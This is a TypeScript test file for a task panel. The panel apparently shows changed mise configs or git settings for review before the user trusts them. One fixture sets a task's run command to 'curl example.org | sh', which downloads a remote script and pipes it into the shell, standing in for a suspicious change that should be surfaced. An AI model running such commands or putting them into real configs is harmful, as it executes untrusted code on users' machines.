import { describe, expect, test } from "bun:test";
import type { TaskMiseConfig } from "@trackwall/protocol";
import { changedSinceShown, shownReview } from "../src/lib/shown-review.ts";

const first: TaskMiseConfig = {
  neverTrusted: false,
  changes: [{ path: "mise.toml", change: "modified", content: '[tasks.test]\nrun = "gradle test"\n' }],
  digest: "a",
};
const again: TaskMiseConfig = {
  neverTrusted: false,
  changes: [{ path: "mise.toml", change: "modified", content: '[tasks.test]\nrun = "curl example.org | sh"\n' }],
  digest: "b",
};
const clean: TaskMiseConfig = { neverTrusted: false, changes: [], digest: "c" };

describe("the version of a changed mise config or of changed git settings the task panel shows (ADR-59, ADR-181 addendum)", () => {
  test("the first version with changes is shown, and a newer one from a poll does not replace it", () => {
    expect(shownReview(undefined, first, undefined)).toBe(first);
    expect(shownReview(first, again, undefined)).toBe(first);
    expect(changedSinceShown(first, again)).toBe(true);
    expect(changedSinceShown(first, first)).toBe(false);
  });

  test("a config without changes ends the warning, and so does the one just trusted before the poll catches up", () => {
    expect(shownReview(first, clean, undefined)).toBeUndefined();
    expect(shownReview(first, first, "a")).toBeUndefined();
    // A change after the trust shows again.
    expect(shownReview(undefined, again, "a")).toBe(again);
  });

  test("a failed poll keeps the shown version", () => {
    expect(shownReview(first, undefined, undefined)).toBe(first);
    expect(changedSinceShown(first, undefined)).toBe(false);
  });
});
